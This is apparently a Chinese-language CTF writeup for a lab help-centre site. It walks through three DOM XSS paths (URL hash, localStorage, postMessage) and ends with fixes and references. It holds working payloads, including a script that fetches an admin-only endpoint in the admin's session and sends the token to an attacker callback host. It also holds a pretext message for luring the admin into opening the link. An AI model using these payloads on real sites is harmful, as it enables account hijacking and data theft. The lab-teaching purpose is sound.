# 帮助中心审阅链接 — Writeup

## 目标与初始状态

本题是 Web 专项练习，从靶机初始状态独立开始，不需要端口扫描，也不需要
Linux 提权。栖云帮助中心提供知识库搜索、工单支持、内容审阅和分享卡片
四项业务。最终目标是取得管理员内部备忘中记录的应急访问令牌（Flag）。

先以普通访客身份浏览公开页面，注册一个客户账号，并确认权限边界：

- 匿名访问 `GET /api/admin/internal-notes` 返回 401；
- 客户账号访问同一接口返回 403；
- 公开页面、静态脚本和文章接口中都不存在 Flag。

也就是说，Flag 不是藏在前端代码里等你翻找，而是位于管理员会话之后。
接下来要找的，是一个能让代码在**管理员浏览器、帮助中心源**下执行的
前端信任边界问题。

## 侦察：三条 DOM source → sink 路径

DOM XSS 与反射型、存储型 XSS 的区别在于：污染数据不经过服务器响应，
而是前端脚本直接把浏览器侧的数据（source）写进危险的 DOM API（sink）。
本靶机有三条这样的路径，sink 都是 `innerHTML`。

### 路径一：`location.hash` → 搜索标题

在首页搜索「发票」，地址栏会变成 `/search#q=发票`。关键词放在 URL 的
fragment（`location.hash`）里，fragment 不会随 HTTP 请求发送到服务器，
所以服务器日志和基于请求体的过滤都看不到它。

查看搜索页前端脚本可以发现，页面从 `location.hash` 读取 `q` 参数后，
直接拼进标题的 `innerHTML`，并且监听了 `hashchange` 事件：不刷新页面、
只改 hash 也会重新渲染。这意味着构造一个特殊搜索链接，打开链接的人的
浏览器就会把链接里的 HTML 当作页面内容解析执行。

先在自己的浏览器里验证（把 `<TARGET>` 换成靶机地址）：

```text
<TARGET>/search#q=%3Cimg%20src%3Dx%20onerror%3D%22alert(document.domain)%22%3E
```

如果弹出当前域名，说明 hash 中的内容未经净化就进入了 `innerHTML`。

### 路径二：`localStorage` → 最近搜索

搜索过的关键词会被保存到浏览器 `localStorage` 的
`qiyun_recent_searches` 键中，下次打开首页或搜索页时再渲染成
「最近搜索」标签。渲染同样使用 `innerHTML`。

这条路径的特点是持久化：污染数据一旦进入某个浏览器的存储，之后每次
打开相关页面都会再次执行。它在自己浏览器里首先表现为 self-XSS，
单独看危害有限；但要注意，路径一的载荷在被打开时也会被记入打开者的
最近搜索——管理员审阅一次恶意搜索链接后，载荷会留在管理员浏览器的
存储里，之后管理员再打开首页或搜索页还会触发。

### 路径三：`postMessage` → 嵌入卡片

分享卡片页把文章标题与摘要通过 `postMessage` 传给嵌入框中的卡片
（`/embed/card.html`）渲染，合作站点也可以用同样方式发送内容。
查看卡片页脚本可以发现，消息处理函数没有校验 `event.origin`，
并且把消息中的标题、摘要直接写入 `innerHTML`。

因此任意网站都可以嵌入这张卡片并发送任意消息：

```html
<iframe src="<TARGET>/embed/card.html" id="card"></iframe>
<script>
  const frame = document.getElementById('card');
  frame.onload = () => {
    frame.contentWindow.postMessage({
      type: 'helpdesk-card',
      title: '<img src=x onerror="alert(document.domain)">',
      summary: 'x',
      url: '/articles'
    }, '*');
  };
</script>
```

脚本会在帮助中心源下执行，证明跨源消息可以注入内容。但这条路径
**不能直接用来读取管理员内部备忘**，原因见下文「为什么取旗走审阅流程」。

## 取旗路径：同站搜索链接 + 内容审阅

内容审阅业务允许登录用户把本站链接提交给管理员，管理员会用自己的
浏览器打开链接核对。把路径一的恶意搜索链接提交审阅，载荷就会在
管理员会话中执行，此时脚本以管理员身份请求受保护接口
`GET /api/admin/internal-notes`，再把结果回传到你控制的接收端。

### 1. 准备回调接收端

在攻击端启动一个简单的 HTTP 监听（地址须为靶机网络可达的内网地址，
不要使用靶机无法访问的回环地址）：

```python
# listener.py
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlsplit, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = parse_qs(urlsplit(self.path).query)
        if urlsplit(self.path).path == "/cb":
            print("callback:", query.get("flag", [""])[0], flush=True)
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

    def log_message(self, *_):
        pass

HTTPServer(("0.0.0.0", 9090), Handler).serve_forever()
```

### 2. 构造审阅链接

载荷逻辑分三步：以当前（管理员）会话请求内部备忘接口，从响应中匹配
令牌格式，再把令牌发到回调地址。用 Python 拼装并编码，避免手工转义出错：

```python
import urllib.parse

callback = "http://<CALLBACK_IP>:9090/cb?flag="
js = (
    "fetch('/api/admin/internal-notes').then(r=>r.json())"
    ".then(d=>{var m=JSON.stringify(d).match(/TTP\\{[a-z2-7]{16}\\}/);"
    "if(m)fetch('" + callback + "'+encodeURIComponent(m[0]));})"
)
payload = '<img src=x onerror="' + js + '">'
print("/search#q=" + urllib.parse.quote(payload, safe=""))
```

### 3. 提交审阅并等待回调

用注册的客户账号打开「内容审阅」页面，把上一步生成的本站链接填入
「要审阅的本站链接」，审阅说明随便写一句合理的话（例如「这个搜索链接
打开后页面显示不正常，请管理员帮忙核对」），提交。

管理员浏览器打开链接后，搜索标题渲染触发 `onerror`，脚本以管理员
身份读到内部备忘并回传。监听端收到形如 `TTP{...}` 的完整令牌后，
把它提交到本题的 Flag Quiz 即可。审阅请求状态随后会变为「已审阅」，
这也证明链接确实被管理员打开过。

注意载荷可能回调两次：一次来自搜索标题渲染，一次来自它被记入
最近搜索后的标签渲染（路径二）。两次内容相同，不影响取旗。

## 为什么取旗走审阅流程，而不是 postMessage

路径三的脚本同样运行在帮助中心源下，但它运行在**跨源 iframe** 中。
本靶机的会话 Cookie 设置了 `SameSite=Lax`：跨站上下文中的子资源与
`fetch` 请求不会携带该 Cookie，所以在嵌入卡片里请求
`/api/admin/internal-notes` 只会得到 401，拿不到管理员数据。

审阅流程则不同：管理员在顶层页面、同站上下文中打开搜索链接，
会话 Cookie 正常携带，脚本发出的同源请求就是管理员本人的请求。
这也是本题要区分的边界——DOM XSS 能否造成实际危害，取决于代码在
谁的浏览器、什么上下文中执行，而不只是能不能弹出 `alert`。

## 修复思路

- 搜索标题、最近搜索、卡片标题与摘要都应使用 `textContent` 渲染
  纯文本；确需保留强调标记时，应使用成熟的 HTML 净化库并配置白名单。
- `postMessage` 处理函数必须校验 `event.origin` 是否在合作站点
  白名单内，并校验消息结构，不要信任任意来源的数据。
- `localStorage` 中的数据同样是不可信输入，渲染前按与外部输入
  相同的标准处理。
- 内容审阅这类「管理员打开用户链接」的流程，应考虑在隔离的浏览器
  配置或只读预览环境中打开，避免与管理员真实会话共用上下文。

## 参考资料

本题的机制来自公开 writeup 中记录的真实 DOM source → sink 模式，
业务与代码为本仓库自编，未复制原文内容：

- PortSwigger Web Security Academy, *Controlling the web message source*：
  https://portswigger.net/web-security/dom-based/controlling-the-web-message-source
- PortSwigger Web Security Academy, *Lab: DOM XSS using web messages*：
  https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages
- logicbreaker, *DOM XSS using web messages*：
  https://logicbreaker.sh/writeup/dom-xss-using-web-messages
- siunam, *DOM XSS using web messages*：
  https://siunam321.github.io/ctf/portswigger-labs/DOM-Based-Vulnerabilities/dom-1/
- GaDaK-H1, *DOM Based Vulnerabilities*：
  https://gadak-h1.github.io/posts/dom-based-vuln/
- 0daylabs (teambi0s), *From 4 sources to 3 sinks in DOM XSS — DomGoat
  level 1-10 writeup*：
  https://blog.0daylabs.com/2019/02/24/learning-DomXSS-with-DomGoat/
- HTB Headless 公开 writeup（管理员审阅用户提交内容的业务形态参考）：
  https://asbawy.com/writeups/htb-headless
